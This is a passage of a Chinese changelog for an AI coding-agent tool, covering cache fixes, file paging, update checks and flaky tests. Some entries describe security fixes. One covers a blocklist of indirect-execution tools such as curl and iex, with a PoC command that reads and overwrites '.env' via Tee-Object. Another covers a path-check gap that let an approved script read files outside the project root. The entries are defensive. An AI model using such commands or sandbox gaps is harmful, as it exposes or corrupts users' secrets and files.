  与 `SubagentStep`（某子代理每轮：当前动作如 `read_file main.go`）两个轻事件；
- 两者 `should_persist() == false`，只喂前端、不进模型上下文、不落盘，零成本回流；
- 前端 `ToolCallDisplayItem` 新增 `subagentProgress`，进度**挂在工具卡片内部**
  （不新增消息、不改对话结构）：标题`并行子代理进度 3/8`，展开后列「已完成」条目
  （按子代理名去重、最多 30 条）与当前动作（子代理名 + 工具）；
- CLI 同步输出「✅ 子代理 X 完成 3/8 — …」，`--verbose` 下额外打印每轮动作；
- 三个宿主（core / cli / gui）都补了穷尽匹配，编译 0 error 0 warning。

### 验证

| 项 | 结果 |
| --- | --- |
| `cargo test --workspace --all-targets` | 全绿（含 5 条 edit_file 诊断新用例、494 条 core 用例） |
| `npx tsc --noEmit` | 0 error |
| `npx vitest run`（GUI） | 22 文件 / 327 用例全绿（含 3 条子代理进度挂载新用例） |
| 变异验证（前端挂载条件改坏工具名） | 2 红，还原后全绿 |

## [1.0.432] — 2026-10-05

### 修复「检查更新永远查不到新版」：release 选版本取错

用户反馈「设置 → 更新 → 检查更新」查不到 v1.0.431。排查结论：**与 release
名字无关**（release 名 `CnCoder v1.0.431`、tag `v1.0.431` 都正确），
而是更新检查**取错了 release**。

#### 1. 根因：Gitee `/releases` 不是按创建时间倒序，`first()` 取到的是最旧的

实测 `GET /releases/chydroid/cncoder/releases?per_page=5`：

```text
[0] v1.0.430  created_at=2026-10-05T15:32:30   ← 更早，却排在第 0 位
[1] v1.0.431  created_at=2026-10-05T20:40:22   ← 更新，却排在第 1 位
```

即「旧版在前、新版在后」。而 `check_update` 里写的是 `releases.first()`，
拿到的永远是列表里**最旧的** release：用户装了 v1.0.430 时，
`is_newer("1.0.430", "v1.0.430")` 为 `false` → **永远提示「已是最新」**。
这也解释了为什么 v1.0.430 那次"看起来能更新"（当时 `first()` 恰好是更新的
版本），到 431 就露馅了。

修复：新增 `pick_latest_release()`（自己比较版本号取最大者，不依赖接口排序），
并抽出纯函数 `decide_update()` 便于单测；`per_page` 5 → 20，避免历史 release
变多时最新版掉出窗口。

#### 2. CLI 的更新检查从未工作过：更新源指向 GitHub，而 release 在 Gitee

`crates/cncoder-cli/src/updater.rs` 的 `check_for_updates` 查的是
`api.github.com/repos/cncoder-community/cncoder/releases/latest` —— 该仓库
`releases/latest` 恒返回 **404**，而该函数遇到非 2xx 直接 `Ok(None)`（静默），
所以 `cncoder --check-update` / `--auto-update` 一直是死的。
现改为查 Gitee（可选读 `GITEE_TOKEN`，与 GUI 侧同一仓库）。

#### 3. 顺带修掉 CLI 侧 `compare_versions_simple` 的 `v` 前缀解析错位

不 trim 前导 `v` 时，tag `v1.0.430` 按 `.` 切分后首段 `v1` 解析失败被丢弃，
变成 `[0, 430]`（丢掉 major=1），与 `v1.0.431` → `[0, 431]` 比较必然错位，
实测 `compare_versions_simple("v1.0.430", "v1.0.431")` 返回 **false**。
函数内已补 `trim_start_matches('v')`。

#### 4. 修掉一处 flaky 测试：`power_inhibit::tests::test_restart_replaces_old`

5 个 power_inhibit 测试共享进程级全局 `GUARD` 且并行执行，
`test_restart_replaces_old` 会在断言前被别的测试替换掉守卫 reason、或中途
被 `stop()` 清空 → 随机变红。已加模块内互斥锁串行化（含
`test_disable_via_env` 改进程级环境变量的干扰）。

#### 验证

| 项 | 结果 |
| --- | --- |
| `cargo test -p cncoder-gui --lib update::` | 4 passed / 0 failed（含新 2 条） |
| `cargo test -p cncoder-cli --bins updater::` | 20 passed / 0 failed（含新 1 条） |
| `cargo test -p cncoder-core -p cncoder-tools` ×2 | 全绿、两次稳定（flaky 已根除） |
| `cargo check -p cncoder-cli --all-targets` | 0 error / 0 warning |
| 变异验证 ×2（GUI / CLI 各退回 `first()`） | 均正确变红 |

新增守门测试：`test_pick_latest_release_ignores_gitee_order`、
`test_decide_update_on_gitee_order`（复现 Gitee 真实返回顺序）。

## [1.0.431] — 2026-10-05

### 死代码清理：删除 tool_cache.rs + 修复 2 条长期悬红测试

### Summary of changes

1.0.430 收尾时遗留的 `tool_cache.rs`（cncoder-core，911 行，带 TTL / LRU /
持久化 / 14 个内部测试，但**生产路径零调用**）经用户确认后删除。
删除过程顺带揪出并修复了 **2 条长期悬红的集成测试** —— 它们红着没人管，
恰好是「红测试被习惯性忽略会掩盖真问题」的现成案例。

### 1. tool_cache.rs 确认为真死代码后删除

按「确保真正无用」的标准走了四步验证：

1. **符号级盘点**：9 个导出项（`cache_insert` / `cache_lookup` /
   `cache_invalidate_file` / `global_tool_cache` / `CachedToolResult` /
   `CacheEntryMeta` / `ToolCacheConfig` / `ToolCacheStats` / `ToolResultCache`）
   在全仓 `.rs` 中只出现在自身与 `lib.rs` 的 `pub use` 重导出——
   executor.rs 里的 `CachedToolResult` 是同名**本地私有 struct**，无关。
2. **非 Rust 侧排查**：TS/VUE/PS1/PY/JSON 无引用（`gitee_release.py` 里的
   提及是 v1.0.430 发布说明的历史文案，保留不动）。
3. **副作用排查**：唯一的"全局"是惰性 `LazyLock<Mutex<...>>`，
   调用时才构造，无启动副作用、无后台线程、无静态注册——删除不改变任何行为。
4. **编译器权威判定**：只摘掉 `lib.rs` 的 `pub mod` + `pub use` 两处声明
   （文件保留），`cargo check --workspace --all-targets`（含 GUI / CLI /
   server / evals 及全部测试目标）**零 error 零 warning** ——
   全 workspace 没有任何一处引用它。随后正式删除
   （lib.rs 450→445 行），删除后全量回归通过。

### 2. 悬红测试修复（2 条，均为期望过期、非产品缺陷）

- **`tools_test::test_all_builtin_tools_registered` / `test_session_tools_on_demand`**
  （core integration）：断言默认工具集 13 / 15 个，实际 14 / 16 ——
  差的一个是 `script`（R13-P3，注册在 `register_builtin_tools` 末尾
  `build_tool()`）。测试期望停在 v1.0.405 的 13 个口径，`script` 接入后
  没同步，一直红着。已更新为 14 / 16 / 17，并把 `script` 纳入
  expected 清单**显式守门**（它历史上出过「代码已写、测试全绿、
  实际从未注册」），变异验证：摘掉 script 注册 → 守门立刻红。
- **`boundary_resource_fault::boundary_write_file_huge_content`**
  （tools）：断言 5MB 文件的读取输出含「工具输出已被截断」。实测一页输出
  261,727 字符（≈256KB）< 512KB 阈值，`cap_tool_output` 本就不该触发；
  实际截断由**分页层**完成（`[FILE_READ_META ... PARTIAL_TRUNCATED]` +
  `[PAGING next_offset=130]`）。断言已改为守真实语义：一页输出 ≤ 512KB
  且必须带分页/截断提示。变异验证：把期望上限压到 10 万字符 → 立刻红。

### 3. 增量编译缓存诱发的两类假故障（**已定位根因，均非环境问题**）

> 初判为"本机环境固有问题、与代码无关"，复盘时换个绕法重跑，**结论被推翻**：
> 两类现象同源——都是**增量编译缓存被污染/锁住**后的下游症状。

- **doctest 4 个失败 → 实为增量缓存诱发**。
  原现象：`cargo test -p cncoder-core --doc` 4 个 doctest 全部
  `Failed to spawn rustc.exe: os error 231（所有的管道范例都在使用中）`，
  4/4 死在 spawn 系统调用、无一个进入编译阶段，看上去像环境资源耗尽。
  改用 `CARGO_INCREMENTAL=0 cargo test -p cncoder-core --doc` 重跑 →
  **`test result: ok. 4 passed; 0 failed`**。
  即：不是环境、不是代码，是 rustdoc 复用被污染的增量缓存后 spawn 子进程异常；
  关掉增量即完全消失。已排除 doctest 内容依赖 `tool_cache`（全仓零引用）。
- **rustc ICE → 同为增量缓存问题**。
  `rmeta/encoder.rs:2448 no entry found for key`，且在不同 crate 间
  「游走」（models → plugins → …），典型的被中断编译留下的脏缓存
  （伴随 `os error 5 拒绝访问`：杀软/残留进程持 `.rmeta` 锁）。
  `CARGO_INCREMENTAL=0` 完全绕开，或在被中断后清理
  `target/debug/incremental` 即可。

**结论**：这两条都**不是「环境限制、无法修复」**，而是有确定绕法的缓存问题。
排查顺序建议固定为：`CARGO_INCREMENTAL=0` → 不行再清 `target/debug/incremental`。
本轮 `build.ps1` 走 `--release` 且发布前清 `release/incremental`，不受影响。

### 验证

| 项 | 结果 |
| --- | --- |
| `cargo check --workspace --all-targets`（删除前，仅摘声明） | 0 error / 0 warning |
| core+tools 全量测试（完整口径，含 integration / boundary / doctest 以外全部 target） | 1932 + 59 + 5 + 494 + 9 + 10 + 20 + 6 + 8 全绿，0 fail |
| 变异验证 ×2（script 守门 / 分页长度守门） | 均正确变红 |
| `CARGO_INCREMENTAL=0 cargo test -p cncoder-core --doc` | **4 passed / 0 failed** |

## [1.0.430] — 稳定性期三项检查：缓存修复、工具可靠性、19 条新测试

### Summary of changes

功能进入稳定期，本轮不再加功能，而是**回头检查**。三项检查各找出真实缺陷，
其中缓存那一项藏着两个生产级 bug —— 而它们能长期存在的原因很朴素：
**`result_cache` 从来没有任何测试**。

### 1. 输入缓存：先摸清有几套实现

盘点后发现「缓存」在本项目指 **6+ 个不同实现**：`result_cache`（工具结果）、
`prompt_cache.rs`（前缀缓存）、`cache_tracker.rs`（前缀哈希违背检测）、
`tool_result_store`、`tool_cache.rs`、`TokenCache`、`McpSchemaCache`、
`embed_cache`、`PricingCache` 等。

顺带发现 `tool_cache.rs`（911 行，带 TTL / LRU / 持久化 / 14 个测试）
在生产路径上**零调用点** —— 是一整套已实现但从未接线的模块。

**教训**：先盘点再动手，否则很容易只改了用户没在意的那个。

### 2. result_cache 修三个缺陷（此前零测试覆盖）

零测试不只是「覆盖率低」，而是**根本不可观测** —— 没有任何接口能看它。

#### ① 缓存永不失效（严重）

mtime 用 `std::fs::metadata(path)`，按**进程当前目录**解析；而 `read_file`
内部用的是 `context.working_dir`。进程 cwd 从不与后者同步，于是相对路径
在 cwd 下不存在 → mtime 恒为 0 → 键恒定 → **文件被改了也不失效**。

后果是「越用越错」：命中率反而接近 100%，返回的全是陈旧内容。

修法：先按工具的解析基准 `resolve_path` 解析成绝对路径再取 mtime；
**取不到就不缓存**（返回 `None` 跳过），宁可少命中也不返回陈旧数据。
绝不 `unwrap_or(0)` —— 那等于「永远不失效」。

#### ② 缓存命中绕过 512KB 输出封顶

原顺序是「先写缓存 → 后 `cap_tool_output`」，而命中时直接 `return`
**跳过封顶**。于是同一份超 512KB 的输出：首读被封顶、二读（命中）原样返回
—— **大输出可以靠缓存绕过封顶**。

修法：改为「先封顶 → 再写缓存」，命中与未命中两条路径口径一致。

#### ③ 只读 MCP 工具清空整个缓存

判定是 `if is_mcp_tool || is_write_operation(...)`，于是**任何** MCP 工具
（含只读的 `builtin_memory` / `builtin_sqlite` / `builtin_github`）
执行前都 `clear_result_cache()` —— 把所有 `read_file` / `search_files`
的缓存作废。这些工具**没有文件副作用**，纯属自伤命中率。

修法：只对**确实有副作用**的 MCP 工具清缓存。

### 3. 内置工具：修一个 schema 与实现不一致

`todo_write` 的 schema 要求 `items.required: ["content"]` 且**未声明**
`description` 字段；而执行代码明确兼容 `description`（注释写「模型输出可能
用任意一种」），agent 层也有测试真的在用 `description`。

**结果是那段兼容代码永远走不到** —— 模型用 `description` 会被 schema 先拦下。
修法：schema 补上 `description` 别名并放宽 `required`（执行层有
`未命名任务` 兜底，不会因缺字段崩溃）。

同时补齐了此前**工具层零覆盖**的工具测试：`todo_write`（参数校验分层、
双字段兼容、空数组）、`kill_background_command`（不存在 ID / 缺参 /
4 种畸形输入不得 panic）、`check_command` 与 `list_background_commands`
（无后台任务时的行为）。

### 4. 一次误判，如实记录

我断言 `args_hash` 用 `args.to_string()` 不做键序归一化，会导致
「语义相同的参数算出不同哈希 → 缓存大量漏命中」。

**实测后确认推断错误**：本项目未启用 serde_json 的 `preserve_order`，
`serde_json::Map` 就是 `BTreeMap`（键自动排序），`to_string()` 本来就规范。

已回滚那项「修复」（它解决的是不存在的问题），但保留注释记录这个
**易复发的脆弱依赖**：一旦有人为别的目的打开 `preserve_order`，
键序问题会立刻出现且**无任何报错」，只表现为「缓存好像不太命中」。

**教训**：关于数据结构默认行为的推断，先读依赖的实际 feature 声明，别靠常识。

### 5. 变异验证

| 变异 | 结果 |
|---|---|
| 键序归一化 → 退回 `to_string` | 测试**仍全绿**（印证本来就没问题） |
| mtime 基准目录 → 退回进程 cwd | `cache_invalidates_when_file_modified` 变红 |
| 封顶顺序 → 退回「先写缓存后封顶」 | **4 条**变红 |

### Verification

- `cncoder-core` 1946 passed / 0 failed
- `cncoder-tools` 494 passed / 0 failed（本轮新增 19）
- 三处变异验证：两处正确变红、一处正确保持绿（并解释了为何）
- GUI cargo check 零告警；前端 `tsc --noEmit` exit 0

## [1.0.429] — 消除 8MB 阈值的能力断层，并补上流式处理接口

### Summary of changes

上一版把「>8MB 走流式」当成了一条能力分界线，事后被证明是错的。
本版消除那条断层，并补上真正能处理超大文件的接口：**流式扫描**。

### 1. 8MB 阈值是倒推的工程值，不是推导出来的

原先的 `READ_STREAM_THRESHOLD_BYTES = 8MB` 由「512MB 硬上限 ÷ 64」反推，
**不对应任何真实约束**：

- 不是上下文预算：模型一次只看 256KB（2000 行 / 一页）；
- 不是内存红线：实测全量路径内存放大 **3.66×**，8MB 文件 → 29MB，
  对桌面应用毫无压力。

真正的问题是它把**文件大小**当成了**是否给精确值**的代理，于是阈值两侧
能力断层：

| | ≤8MB | >8MB（v1.0.428） |
|---|---|---|
| 精确 `total_lines` | 有 | **无**（只给下界 `N+`） |
| 文件指纹 | 有 | **无** |
| 精确 `next_offset` | 有 | 无 |

7.9MB 与 8.1MB 的源码文件能力天差地别——**这是悬崖，不是量级差异**。
后果很具体：模型看到 `total_lines=>2001` 会以为文件只有 2001 行，
转而去读并不存在的第 2002 行。

### 2. 两侧能力现已一致

- **精确 `total_lines`**：流式数一遍换行即可（O(file) 时间 / O(1) 内存），
  不再需要全文物化；
- **文件指纹**：流式下改用「窗口内容 + 文件元信息」口径登记，
  比对时**按口径分派**。

### 3. 指纹口径：一个不写清就会出大问题的坑

两侧口径不同，若直接拿全文哈希去比窗口哈希，**每一次编辑都会被判为
「内容已过期」**——那比不做检测更糟，因为它会把正确的编辑全拦下来，
模型陷入无法推进的死局。

故 `FileFingerprint` 带上口径标记（`Full` / `Windowed`）与登记时的
`(len, mtime)`：口径不同则只比元信息。已用 PoC 测试钉死
（文件未改 → 不判过期；被改写 → 判过期）。

### 4. 新增 `tools.grep_lines(path, needle)`：流式处理接口

`read_all` 把每页 `push_str` 累成**单个字符串**，于是 500MB 的日志读到
1MiB 就被截断——**剩下 499MB 一个字节都拿不到**。那不叫省 token，
叫把数据永久丢在门外。

`grep_lines` 改为「读一行 → 匹配 → 丢弃这一行」：

- 内存 O(一行)，与文件大小**无关**；
- 返回 `{count, first, last, truncated}`，模型只看到统计结论；
- 路径经 `resolve_path` 校验，与 `read_file` **同一套**权限规则。

### 5. 一个必须记住的架构事实

`grep_lines` 最初用 async + `block_on`，测试直接 panic：
`Cannot start a runtime from within a runtime`。
原因是脚本本来就跑在 `run_pass` 的 `rt.block_on` 内，**再建一个就是嵌套**。

脚本跑在专用线程（`cncoder-script`，16MiB 栈）上，那条线程不服务任何
tokio worker，故同步 `std::fs` 阻塞 IO 完全安全，且实现更简单。

### 6. 发布前的交叉审计：又查出 6 个真实缺陷

自查之后又派了两个独立 agent 做**只读交叉审计**（不给它们改代码的权限，
只要求"必须有代码依据"）。查出的问题里有一条是**安全漏洞**。

#### ① 安全：`grep_lines` 成了比 `read_file` 更宽松的后门

`resolve_path` 第一步就看 `current_tool_name` 是否在 `runtime_overrides`，
是则走**宽松分支**（只拒 `..`，**不检查项目根**）。而 `script` 工具
`requires_approval = true` —— 用户批准后 agent 会把 `"script"` 插入
`runtime_overrides`，脚本执行期间 `current_tool_name` 正是 `Some("script")`。

于是 `tools.grep_lines("<项目外绝对路径>", ...)` **能读到项目外文件**，
而同一脚本里 `tools.invoke("read_file", 同一路径)` 会被拒
（`current_tool_name` 被改写成 `"read_file"`，不在 overrides 里）。

更糟的是 `current_tool_name` 全局粘滞（无恢复），导致同一段脚本
**第 1 趟宽松、第 2 趟之后严格** —— 安全语义随趟数漂移。

修法：`grep_lines` 造一个 `current_tool_name` 为空的 context 副本，
令 `resolve_path` **必定**走严格分支。

#### ② `paging_next_offset` 会解析到被读文件的正文里

旧实现用 `text.find("next_offset=")` 搜**全文**，而 `read_file` 的输出是
「元信息 → **正文** → `[PAGING ...]`」—— 正文在机器段之前。

触发条件极其现实：**本仓库自己的 `executor.rs` 里就写着 `next_offset={}`**。
用它 `read_all` 就会命中正文那一处：数字形态跳到错误页；
`{}` 形态 parse 失败返回 -1，于是**只读一页就停**，
且 `complete` 仍为 `false`，脚本与模型都无从察觉。

修法：改为**按行匹配行首**的标记行。**第一版改成 `rfind` 仍不够** ——
测试证明当每行正文都含 `[PAGING ...]` 时，`rfind` 命中的仍是正文那一处；
只有「行首匹配」才天然不被行内关键字骗过（正文行首是行号）。

#### ③ `read_all` 在大文件上会静默丢数据 —— **最深的一条，修了两轮才干净**

第一版修法（去掉 `limit`）**只解决了一半**。实测发现更深的问题：

1. 单页 1MiB **恰好等于** rhai 字符串上限，而页内容经 `read_file` 加上
   `{:>6}\t` 行号前缀后**必然超出** → 每页被 `to_outcome_raw` head/tail
   截掉中间一半；
2. 累计拼起来远超上限后，rhai 在字符串运算时抛
   `Length of string too large` —— 这是**硬失败**而非截断，
   整个脚本直接退出，模型什么都拿不到。

**架构性结论**：`read_all` 把全量拼成单字符串，而字符串有 1MiB 硬上限
——**这条路对大文件本身就是错的**。而「调大上限」不可行：上限护沙箱，
且模型上下文本身也装不下 1MiB 以上原文。

最终方案：
- 累加时**主动截断**到上限的一半（留 `push_str` 的缓冲余量），
  而非等 rhai 抛错；
- 返回新增 **`clipped`** 字段，如实报告 `text` 是否被截断，
  且 `complete` 在截断时强制为 `false`；
- **明确职责边界**：小文件用 `read_all`，大文件用 `grep_lines`
  （流式，内存 O(一行)，与文件大小无关）；
- 工具描述同步写清两者分工与 `clipped` 语义。

#### ④ `MAX_PASSES = 12` < `READ_ALL_MAX_PAGES = 32`：上限彼此不可达

`read_all` 每趟只登记一页，故实际最多读 12 页，`READ_ALL_MAX_PAGES = 32`
是够不到的死常量。宿主注释当时还写着「READ_ALL_MAX_PAGES 已把页数封顶」，
**与代码事实相反**。修法：`MAX_PASSES = READ_ALL_MAX_PAGES + 1`。

#### ⑤ `count()` 读的是「本趟待执行数」，多趟下第 2 趟起恒为 0

`calls` 每趟被 `take_calls()` drain 空，而 `host.rs` 把它描述成「已登记数」。
模型很自然会写 `for i in 0..tools.count()` —— 第 2 趟 `n=0` → 循环不执行
→ `sink` 全空 → 宿主判定「脚本未产生输出」而整体失败，
脚本作者从任何一趟都看不出原因。修法：改读 `all_calls`（累计）。

#### ⑥ offset 越界时谎报规模，且把 9MB 文件说成「空文件」

流式路径阶段 1 遇 EOF 就 break，但 `skipped` 没回传，调用方仍用**传入的
offset** 算元信息：`offset=200000 collected=0` → `total_lines=200000`
（真实 100000）+ 首尾倒置的 `read_range` + `status=COMPLETE`。
更严重的是 `file_is_blank`：空窗口上 `all()` 对空迭代器返回 **true**，
于是一个 9MB 非空文件被告知 **(空文件)** —— 模型据此覆盖写入就损坏文件。
全量路径靠 `offset.min(all_lines.len())` 钳位躲过了，流式路径没有对应保护。

修法：`ReadPage` 携带实际 `skipped` 与 `hit_eof_during_skip`，
越界时**绝不**报「空文件」。

#### ② 的修复过程（我错了两次，值得记）

- 第 1 版改 `rfind` → 测试打回：每行正文都含标记时，
  `rfind` 命中的仍是正文那一处；
- 第 2 版改**按行匹配行首** → 通过。正解是：正文行首是行号（`{:>6}\t`），
  绝无可能是 `[PAGING`。

**教训**：改完必须跑测试。我一度以为 `rfind` 就够了。

#### 审计还确认了「没问题」的部分（同样有价值）

- 锁顺序 / AB-BA 死锁：不存在（三把锁的唯一嵌套点在 `record`）
- `count_lines_streaming` 与 `lines().count()` 在**所有边界**（空文件 /
  末行无换行 / 单个 `\n` / `a\n\n` / `a\nb`）逐个验证一致
- `resolve_path` 的逃逸覆盖完整：NUL、`..`、符号链接（含目标不存在的
  上溯）、Windows 大小写、UNC 与 verbatim 前缀
- `run_pending_calls` 保序且对未执行项填占位，故预算耗尽时不错位
- 指纹口径分派方向正确（不会「每次编辑都判过期」）

### 7. 一条**没有**写测试的修复（如实说明）

审计指出 `current_file_meta` 在 mtime 早于 UNIX_EPOCH 时返回 `None`
（`duration_since` 对负值返回 Err），导致从 tar/zip 解压出的文件不登记指纹，
模型刚读完却收到「请先 read_file」的误导提示，进而陷入
「反复读、反复失败」的死循环。

**已修**（改用 `unwrap_or(0)`），但**没写测试** —— Rust 标准库不提供
设置 mtime 的 API，无法构造「1970 之前」的文件。写一个恒返回 true 的
假 helper 只会让测试永远通过、给人虚假的安全感。正确性依据是代码走查：
`.ok()?` → `None` 的唯一触发条件就是负值，改用 `unwrap_or(0)` 即消除。

### Verification

- `cncoder-core` 1946 passed / 0 failed
- `cncoder-tools` 475 passed / 0 failed（本轮新增 11）
- **变异验证**：把 `paging_segment` 退回「全文搜子串」→ 对应测试正确变红，
  证明它有牙（这正是审计指出的原始缺陷）
- 实测内存放大：全量 3.66× vs 流式 0.08×（8MB 文件，省 43.8 倍）
- GUI cargo check 零告警；前端 `tsc --noEmit` exit 0

## [1.0.428] — 大文件读取改为分页，且分页由脚本层自动完成

### Summary of changes

上一版让 script 工具「看得比模型多」，但读大文件时模型仍要把整份文件搬进上下文。
本版把「分页」这件事从模型手里彻底拿走：模型侧一次只取一页，脚本层自动翻完整份文件。
过程中修掉 3 个既有缺陷 —— 它们的共同点是**功能正常、代价悄悄翻倍**。

### 1. read_file 改为分页，且永远给出续读信号

- 默认一页 = **2000 行 / 256KB**（此前是「读到文件末尾」，上限 10MB）；
- 只要还有内容没读到，末尾一定给出机器可解析的
  `[PAGING next_offset=N next_start_line=M has_more=true]`；
- 大于 8MB 的文件走**流式路径**：跳过段只数换行不解码，瞬时内存从约 4~5 倍
  文件体积降到 O(1) + 窗口；此时 `total_lines` 给下界 `N+`，不做全文扫描；
- 行数与字节数**双限**：只限行数挡不住一行几 MB 的 JSONL；按行回退天然保护
  UTF-8 多字节边界。

### 2. 三个既有缺陷

| 缺陷 | 后果 |
|---|---|
| 只给 `limit`（不给 offset）时 `limit` 被整个丢弃 | 模型说「读 200 行」，实际拿到整个文件 |
| 传了 `limit` 时不给续读信号 | 模型以为文件只有 200 行，后面 800 行永远读不到 |
| 结果缓存键不区分额度模式 | 脚本命中模型侧的小结果，双额度**静默失效** |

第三条最隐蔽：所有工具都「成功」，只是脚本拿到的数据比预期少。

### 3. script 从两趟升级为有界多趟 —— 自动分页的前提

固定两趟下，第 2 趟只能读第 1 趟的结果，不可能「读完第 1 页再决定读第 2 页」，
而这恰是大文件处理的全部工作量所在。

- 停机条件：本趟无新调用 / 达 12 趟上限 / 预算耗尽；
- 配套**同参去重**：`(工具名, 规范化参数)` 已登记过则返回原序号
  （键用序列化回写的规范形式，故 JSON 键顺序不同也算同一调用）。
  没有它，重放时那句 `invoke` 每趟都产生新调用，循环**永不停机**；
- 结果改为**累积追加**，第 k 趟能看到前 k-1 趟的全部结果。

新增 `tools.read_all(path, max_pages)` → `{text, pages, complete, ok}`：
每趟至多登记一页，自动翻到 EOF，拼接时剥掉机器可读行。
模型只写一句 `read_all`，不需要知道分页存在。

脚本模式页额度放大到 **20000 行 / 1MiB**（模型侧 2000 行 / 256KB）。

### 4. 工具描述与脚本层分工

- `read_file`：说清「默认一页 + 末尾给 next_offset」，并指向 script 的 `read_all`
  处理「要整份」的场景；
- `script`：API 列表加入 `read_all` 与分页信号解析，指南明确
  「结果不是立刻可读，但脚本会自动进入下一轮，无需模型干预」。

### Verification

- `cncoder-core` 1946 passed / 0 failed；`cncoder-tools` 465 passed / 0 failed（本轮新增 13）
- 变异验证：恢复 `limit` 丢弃缺陷 → 对应测试变红；
  移除两道去重检查 → 去重测试变红（第一版变异只移除一道、测试未变红，
  由此确认双检查是必要的防御纵深）
- 跨 crate 契约测试：`optimize_tool_result_content` 压缩元信息时**必须保留**
  PAGING 段，否则模型把一页当全文、分页静默失效
- GUI cargo check 零告警；前端 `tsc --noEmit` exit 0

## [1.0.427] — 误报的安全限制、4 类工具失败，以及 script 双额度真正落地

### Summary of changes

三项互不相关但有共同点的修复：表面症状（右上角红弹窗、工具调用失败、script 工具省不了 token）
最初都被归因到错误的地方，逐个查到真根因后才动手。

### 1. 红色弹窗「路径逃逸了项目根目录」——与权限无关

用户把权限设为「全权」后弹窗依旧出现，因此怀疑是权限配置问题。真实原因是
**两个项目根真相源分裂**：

| 字段 | 更新时机 | 实际使用者 |
|---|---|---|
| `AppState.project_root` | 每次切项目 | executor / agent（**权威值**） |
| `config.general.project_root` | 仅 `set_config`，且持久化 | 偏偏是 `read_file` 在读 |

证据：`config.toml` 记着 `project_root='E:/develop/daka'`，而报错文件在
`E:/develop/csip-php/`。校验压根没走到权限判定那一步。

修复：`get_project_root` 改读权威字段；同时把 Editor 中「回读改动内容做 diff 预览」
的失败从 `toast("error")` 降级为 `console.warn` —— 那只是预览体验，文件本身早已写盘成功。

### 2. 夜间会话 225 次工具调用逐条归因

| 失败 | 真根因 | 处理 |
|---|---|---|
| `write_file`「创建目录失败:目标已存在」 | 父路径 `testtemp` 是**文件**，`create_dir_all` 的 `AlreadyExists` 被直译，模型看不懂于是反复改文件名重试 | 显式探测父路径是否被文件占用，给出可行动诊断 |
| 只读命令读 `.env` 被拦 | ① `\|` 被列为链式操作符；② 命令以 `$c = ` 赋值前缀开头，`starts_with("get-content ")` 永不命中；③ **命令含 `;`，仅修管道仍会被拒** | 见下方加固说明 |
| `search_files` 缺 `pattern` | 模型真实意图是列目录 | 错误改为明确引导到 `list_directory` |
| `edit_file` 0 处匹配 | **非缺陷**：目标文件早已被改写成另一种形式，模型持过期内容编辑 | 不改动。三层匹配（精确→行尾容忍→整行空白容忍）已覆盖缩进差异 |

#### 配置文件保护的加固：把「链式即拒」换成逐语句只读判定

旧逻辑见到 `;` / `|` 就整条拒绝，代价是把 PowerShell 最常见写法一并拒掉。
改为 `command_is_read_only` 逐语句判定，并由**两道独立防线**兜底：

1. `has_shell_write_operator` 关键字扫描（覆盖整个命令串，含管道右侧）；
2. 间接执行黑名单（`python` / `node` / `iex` / `curl` 等）。

这里修正了一个自己引入的安全回归：写操作列表原先只认 `tee `（带空格，bash 风格），
而 PowerShell 是 `Tee-Object`（连字符）—— 若不补 `tee-object`，命令
`Get-Content .env | Tee-Object -FilePath .env` 会以 `get-content` 开头被判只读而放行。
现已补齐 `tee-object` / `export-csv` / `rename-item` / `[IO.File]::AppendAllText` 等，并用 5 条 PoC 测试钉死。

### 3. script 双额度：先走错路，再回到正解

**错误尝试**：给 `tool_result_store` 加「内容指纹 → 完整结果」反查。这是死路 ——
agent 层写入 store 的正是 `ToolExecutionResult.content` 本身，
按自己的指纹反查永远只能查到自己。已完全拆除。

**正解**：瓶颈在**截断发生的位置**，不在落盘环节。
`truncate_output_smart` / `_v2` 是 28 个调用点唯一的收口，
在这两个函数里按 task-local 标记放宽额度即可，一处改动覆盖全部工具。

额度模型（对齐 Pi）：

| 视角 | 额度 |
|---|---|
| 模型可见 | 50KB / 脚本输出 40KiB |
| 脚本可见 | 1 MiB（短预览 <8KB 不参与放宽） |

补充认知：`max_file_read_size` 默认已是 10MB，`read_file` 本就没被砍；
真正让「脚本与模型看到同一份」的是**自我截断到 50KB** 的工具。

### 4. 修正一个反复数轮的单测失败

`test_run_command_background` 连续多轮失败，此前被当作「既有失败」结案。
本次做最小复现建模并实测定时任务：本机 PowerShell 冷启动 **630~690ms**，
而测试只睡 800ms 后单次断言 —— 余量不足 120ms，任何 CPU 争用都会超时。
产品逻辑没错（进程确实没退出），错的是「固定时长等待」这一策略本身。
改为轮询至结束并带超时上限，测试不再依赖机器速度。

### 验证

- `cncoder-core`：1945 passed / 0 failed
- `cncoder-tools`：453 passed / 0 failed（含本轮修复的后台进程用例）
- `cncoder-gui`：`cargo check` 零错误零告警
- 前端 `tsc --noEmit`：exit 0

## [1.0.426 & CLI] — Command Hook 在管道资源紧张时 100% 失败（真缺陷）

### Summary of changes

修复一个让**所有 Command 型 Hook 静默失效**的缺陷。
表面症状只是单个单测变红，实际影响范围大得多：用户配置的 hook 命令
在本机永远不会被执行，且没有任何报错提示。

### 现象

`agent::tests::test_p01_prepare_request_passing_gate` 连续三轮测试失败，
错误为：

```text
Hook 执行失败: IO 错误: 所有的管道范例都在使用中。 (os error 231)
```

os error 231 = `ERROR_PIPE_BUSY`。

### 真根因（最小复现实测，非推断）

`hooks.rs::run_hook_command` 给 hook 子进程分配了 **3 个匿名管道**
（stdin / stdout / stderr 全部 `Stdio::piped()`）。

写最小复现程序穷举管道组合，对照矩阵结果极其明确：

| 管道组合 | 结果 |
|---|---|
| `null + piped + piped` | OK |
| `piped + piped + null` | FAIL(231) |
| `piped + piped + piped` | FAIL(231) |
| `inherit`（不用管道） | OK |
| `std::process::output()` | OK（Windows 上它用临时文件而非管道） |

**结论：只要 stdin 设 `piped` 就必然失败**，压力测试 40/40 全挂，
与系统负载无关。在管道资源受限的环境（CI、容器、长期运行的开发环境）
上会全面失效。

> 前两轮修这个问题时，我用「在干净树复现同样失败 → 判定既有问题 → 放过」
> 的方式把它打发了三轮。**这个推理只能证明「不是本轮改动引入」，
> 不能证明「不需要修」。** 若第一轮就写最小复现穷举变量组合，
> 即可直接定位到「stdin= piped 必挂」。

### 修复

1. **`spawn()` 失败时优雅降级**：`raw_os_error() == 231`（或消息含「管道」）
   时改用 `stdin = null` 重新 spawn，上下文改由环境变量
   `CNCODER_HOOK_CONTEXT` 传入。
   非管道错误（权限不足、命令不存在等）**原样抛出** ——
   否则降级逻辑会掩盖真实的配置问题。
2. **stdin 写入失败不再冒泡**：`stdin.write_all(...).await?` 改为吞掉错误
   仅记 warning。命令压根不读 stdin（如 `echo ok`）时写失败属正常情况，
